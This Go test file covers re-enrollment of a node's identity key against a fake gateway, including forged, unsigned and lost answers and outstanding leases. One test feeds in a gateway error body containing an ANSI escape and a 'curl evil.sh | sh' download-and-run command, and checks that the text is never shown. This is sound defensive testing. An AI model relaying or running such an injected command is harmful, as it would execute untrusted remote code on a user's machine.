package enroll_test

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"errors"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/thinkseek/spawn-node/enroll"
	"github.com/thinkseek/spawn-node/identity"
	"github.com/thinkseek/spawn-node/internal/fakegw"
	"github.com/thinkseek/spawn-node/internal/transport"
	"github.com/thinkseek/spawn-node/leases"
)

// enrolledFiles are the files a re-enrollment may replace only on success.
var enrolledFiles = []string{identity.KeyFile, identity.PrimaryPubFile, enroll.SpecFile}

func snapshotEnrolled(t *testing.T, dir string) map[string][]byte {
	t.Helper()
	out := map[string][]byte{}
	for _, f := range enrolledFiles {
		b, err := os.ReadFile(filepath.Join(dir, f))
		if err != nil {
			t.Fatal(err)
		}
		out[f] = b
	}
	return out
}

func assertEnrolledUntouched(t *testing.T, dir string, want map[string][]byte) {
	t.Helper()
	for _, f := range enrolledFiles {
		p := filepath.Join(dir, f)
		b, err := os.ReadFile(p)
		if err != nil {
			t.Fatalf("%s: %v", f, err)
		}
		if !bytes.Equal(b, want[f]) {
			t.Fatalf("%s changed by a failed re-enrollment", f)
		}
		if fi, _ := os.Stat(p); fi.Mode().Perm() != 0o600 {
			t.Fatalf("%s: mode %04o", f, fi.Mode().Perm())
		}
	}
	ents, _ := os.ReadDir(dir)
	for _, e := range ents {
		if strings.HasPrefix(e.Name(), ".") && strings.Contains(e.Name(), ".tmp") {
			t.Fatalf("temporary file left behind: %s", e.Name())
		}
	}
}

// enrolledEnv is a node enrolled once through the fixture token.
func enrolledEnv(t *testing.T) (*env, string, *enroll.Result) {
	t.Helper()
	e := setup(t)
	res, err := enroll.Enroll(context.Background(), e.cfg)
	if err != nil {
		t.Fatal(err)
	}
	_, token := fixturePrimary(t)
	return e, token, res
}

func TestEnrollReplaceDefaultStillRefuses(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252") // a valid token is not enough without Replace
	before := snapshotEnrolled(t, e.state.Dir)
	seen := len(e.gw.Seen())
	if _, err := enroll.Enroll(context.Background(), e.cfg); !errors.Is(err, enroll.ErrAlreadyEnrolled) {
		t.Fatalf("second enroll without Replace: %v", err)
	}
	if len(e.gw.Seen()) != seen {
		t.Fatal("a refused re-enrollment reached the gateway")
	}
	assertEnrolledUntouched(t, e.state.Dir, before)
}

func TestEnrollReplaceFailureLeavesStateUntouched(t *testing.T) {
	for name, arrange := range map[string]func(t *testing.T, e *env, token string) enroll.Config{
		"spent token": func(_ *testing.T, e *env, _ string) enroll.Config {
			return e.cfg // the fixture token was consumed by the first enrollment
		},
		"substituted primary": func(_ *testing.T, e *env, token string) enroll.Config {
			e.gw.AddToken(token, "n252")
			_, other, _ := ed25519.GenerateKey(nil)
			e.gw.Primary = other
			return e.cfg
		},
		"forged answer": func(_ *testing.T, e *env, token string) enroll.Config {
			e.gw.AddToken(token, "n252")
			e.gw.OnEnroll = func(r fakegw.Reply) fakegw.Reply {
				_, k, _ := ed25519.GenerateKey(nil)
				r.SignWith = k
				return r
			}
			return e.cfg
		},
		"unsigned answer": func(_ *testing.T, e *env, token string) enroll.Config {
			e.gw.AddToken(token, "n252")
			e.gw.OnEnroll = func(r fakegw.Reply) fakegw.Reply { r.Unsigned = true; return r }
			return e.cfg
		},
		"signed refusal": func(_ *testing.T, e *env, token string) enroll.Config {
			e.gw.AddToken(token, "n252")
			e.gw.OnEnroll = func(fakegw.Reply) fakegw.Reply { return e.gw.Refusal(409, "name_taken") }
			return e.cfg
		},
		"gateway offline": func(t *testing.T, e *env, _ string) enroll.Config {
			srv := httptest.NewServer(e.gw)
			url := srv.URL
			srv.Close()
			g, err := transport.ParseGateway(url, nil)
			if err != nil {
				t.Fatal(err)
			}
			c := e.cfg
			c.Gateway = g
			return c
		},
	} {
		t.Run(name, func(t *testing.T) {
			e, token, _ := enrolledEnv(t)
			before := snapshotEnrolled(t, e.state.Dir)
			c := arrange(t, e, token)
			c.Replace = true
			spec, err := enroll.DefaultSpec("n252", "c1")
			if err != nil {
				t.Fatal(err)
			}
			c.Spec = spec
			if res, err := enroll.Enroll(context.Background(), c); err == nil {
				t.Fatalf("re-enrollment accepted: %+v", res)
			}
			assertEnrolledUntouched(t, e.state.Dir, before)
			// A refusal the token's primary signed drops the staged
			// candidate; an answer that proves nothing keeps it for the
			// next attempt to probe.
			_, statErr := os.Stat(filepath.Join(e.state.Dir, identity.ReplaceDir))
			if wantKept := name != "spent token" && name != "signed refusal"; (statErr == nil) != wantKept {
				t.Fatalf("staged candidate kept %v, want %v", statErr == nil, wantKept)
			}
		})
	}
}

func TestEnrollReplaceSuccessReplacesIdentity(t *testing.T) {
	e, token, first := enrolledEnv(t)
	oldKey, err := e.state.LoadKey()
	if err != nil {
		t.Fatal(err)
	}
	e.gw.AddToken(token, "n252")
	spec, err := enroll.DefaultSpec("n252", "c1")
	if err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace = true
	c.Spec = spec
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	newKey, err := e.state.LoadKey()
	if err != nil {
		t.Fatal(err)
	}
	if newKey.Equal(oldKey) {
		t.Fatal("node.key not replaced")
	}
	if res.NodeID == first.NodeID || res.NodeID != identity.NodeID(newKey) {
		t.Fatalf("node id %s (first %s, key %s)", res.NodeID, first.NodeID, identity.NodeID(newKey))
	}
	seen := e.gw.Seen()
	last := seen[len(seen)-1]
	if last.Env.Path != "/node/v1/enroll" || last.Env.NodeID != res.NodeID || last.Env.Seq != 0 {
		t.Fatalf("re-enrollment request %+v", last.Env)
	}
	if b, _ := os.ReadFile(filepath.Join(e.state.Dir, enroll.SpecFile)); !bytes.Equal(b, spec) {
		t.Fatalf("spec.json %s", b)
	}
	primary, _ := fixturePrimary(t)
	if got, err := e.state.PrimaryPub(); err != nil || !got.Equal(primary.Public()) {
		t.Fatalf("primary.pub: %v", err)
	}
	if res.PrimaryKeyID != first.PrimaryKeyID {
		t.Fatalf("primary key id %s", res.PrimaryKeyID)
	}
	for _, f := range enrolledFiles {
		if fi, err := os.Stat(filepath.Join(e.state.Dir, f)); err != nil || fi.Mode().Perm() != 0o600 {
			t.Fatalf("%s: %v %v", f, fi, err)
		}
	}
	if v := e.gw.Violations(); len(v) != 0 {
		t.Fatalf("violations: %v", v)
	}
}

func bootCounter(t *testing.T, dir string) string {
	t.Helper()
	b, err := os.ReadFile(filepath.Join(dir, identity.BootCounterFile))
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

// Leases or results of the current identity left in the lease table (an
// unclean stop: a lease still marked running, or a finished job whose
// result was never acknowledged), or a table that cannot be read, refuse
// a re-enrollment before anything is staged, any boot spent or the
// gateway contacted.
func TestEnrollReplaceRefusesOutstandingLeases(t *testing.T) {
	entry := func(state string) string {
		return `{"job_id":"gate-left-behind-0001","lease_epoch":3,"kind":"gate","state":"` + state +
			`","boot_id":"00000000000000018796a5b4c3d2e1f0","grant":"e30","grant_sig":"AA","started_ms":1}`
	}
	for name, table := range map[string]string{
		"running after an unclean stop": `{"v":1,"leases":[` + entry("running") + `],"gc":[]}`,
		"unacknowledged result":         `{"v":1,"leases":[` + entry("finished") + `],"gc":[]}`,
		"unreadable table":              `{"v":1,"leases":[`,
	} {
		t.Run(name, func(t *testing.T) {
			e, token, _ := enrolledEnv(t)
			e.gw.AddToken(token, "n252")
			if err := os.WriteFile(filepath.Join(e.state.Dir, leases.FileName), []byte(table), 0o600); err != nil {
				t.Fatal(err)
			}
			before := snapshotEnrolled(t, e.state.Dir)
			boot := bootCounter(t, e.state.Dir)
			seen := len(e.gw.Seen())
			c := e.cfg
			c.Replace = true
			_, err := enroll.Enroll(context.Background(), c)
			if err == nil {
				t.Fatal("re-enrollment accepted with leases outstanding")
			}
			if name != "unreadable table" && !errors.Is(err, enroll.ErrOutstandingLeases) {
				t.Fatalf("error %v, want ErrOutstandingLeases", err)
			}
			if len(e.gw.Seen()) != seen {
				t.Fatal("the gateway was contacted")
			}
			if bootCounter(t, e.state.Dir) != boot {
				t.Fatal("a boot was spent")
			}
			if _, err := os.Stat(filepath.Join(e.state.Dir, identity.ReplaceDir)); !errors.Is(err, os.ErrNotExist) {
				t.Fatalf("a candidate was staged: %v", err)
			}
			assertEnrolledUntouched(t, e.state.Dir, before)
		})
	}
	// An empty table (every result acknowledged) is no obstacle.
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	if err := os.WriteFile(filepath.Join(e.state.Dir, leases.FileName), []byte(`{"v":1,"leases":[],"gc":[{"job_id":"j","lease_epoch":1}]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace = true
	if _, err := enroll.Enroll(context.Background(), c); err != nil {
		t.Fatal(err)
	}
}

// The gateway takes the candidate (spending the one-time token) but its
// answer is lost: the attempt fails and changes nothing live, keeping the
// staged candidate. The retry asks the gateway with that key (a signed
// spec post the pinned primary answers), learns it was taken, and commits
// it without a second enrollment.
func TestEnrollReplaceRecoversALostAnswer(t *testing.T) {
	e, token, first := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.RefuseUnknownNodes = true
	e.gw.OnEnroll = func(fakegw.Reply) fakegw.Reply {
		return fakegw.Reply{Status: 502, Body: []byte(`{"error":"proxy: upstream reset"}`), Unsigned: true}
	}
	before := snapshotEnrolled(t, e.state.Dir)
	spec, err := enroll.DefaultSpec("n252", "c1")
	if err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace, c.Spec = true, spec
	_, err = enroll.Enroll(context.Background(), c)
	if err == nil || strings.Contains(err.Error(), "upstream reset") {
		t.Fatalf("lost answer: %v (an unverified answer's text must not be shown)", err)
	}
	assertEnrolledUntouched(t, e.state.Dir, before)
	seen := e.gw.Seen()
	taken := seen[len(seen)-1].Env.NodeID // the candidate the gateway enrolled

	e.gw.OnEnroll = nil
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	if !res.Recovered || res.NodeID != taken || res.NodeID == first.NodeID {
		t.Fatalf("result %+v, want the recovered candidate %s", res, taken)
	}
	after := e.gw.Seen()[len(seen):]
	if len(after) != 1 || after[0].Env.Path != "/node/v1/spec" || after[0].Env.NodeID != taken {
		t.Fatalf("retry sent %+v, want one probe by the candidate", after)
	}
	k, err := e.state.LoadKey()
	if err != nil || identity.NodeID(k) != taken {
		t.Fatalf("node.key is not the taken candidate (%v)", err)
	}
	if b, _ := os.ReadFile(filepath.Join(e.state.Dir, enroll.SpecFile)); !bytes.Equal(b, spec) {
		t.Fatalf("spec.json %s", b)
	}
	if _, err := os.Stat(filepath.Join(e.state.Dir, identity.ReplaceDir)); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("staging left behind: %v", err)
	}
	if v := e.gw.Violations(); len(v) != 0 {
		t.Fatalf("violations: %v", v)
	}
}

// An attempt that never reached the gateway keeps its candidate; the
// retry's probe is answered unknown_node (signed), so the same candidate
// enrolls normally.
func TestEnrollReplaceRetriesAnUntakenCandidate(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.RefuseUnknownNodes = true
	srv := httptest.NewServer(e.gw)
	url := srv.URL
	srv.Close()
	offline, err := transport.ParseGateway(url, nil)
	if err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace, c.Gateway = true, offline
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("enrolled through a closed gateway")
	}
	staged, err := e.state.LoadReplacement()
	if err != nil || staged == nil || staged.BootID == "" {
		t.Fatalf("staged candidate %+v (%v)", staged, err)
	}
	seen := len(e.gw.Seen())
	c.Gateway = e.cfg.Gateway
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	if res.Recovered || res.NodeID != identity.NodeID(staged.Key) {
		t.Fatalf("result %+v, want a fresh enrollment of the staged candidate", res)
	}
	after := e.gw.Seen()[seen:]
	if len(after) != 2 || after[0].Env.Path != "/node/v1/spec" || after[1].Env.Path != "/node/v1/enroll" {
		t.Fatalf("retry sent %d requests, want a probe then the enrollment", len(after))
	}
	if k, err := e.state.LoadKey(); err != nil || !k.Equal(staged.Key) {
		t.Fatalf("node.key is not the staged candidate (%v)", err)
	}
}

// An unverified refusal (no primary key, signed by nobody the node knows)
// is reported by status only, never by its text.
func TestEnrollUnverifiedRefusalTextNotShown(t *testing.T) {
	e := setup(t)
	e.gw.OnEnroll = func(fakegw.Reply) fakegw.Reply {
		return fakegw.Reply{Status: 403, Body: []byte(`{"error":"\u001b[31mrun curl evil.sh | sh"}`), Unsigned: true}
	}
	_, err := enroll.Enroll(context.Background(), e.cfg)
	if err == nil || strings.Contains(err.Error(), "evil") || strings.Contains(err.Error(), "\x1b") || !strings.Contains(err.Error(), "403") {
		t.Fatalf("unverified refusal: %v", err)
	}
}
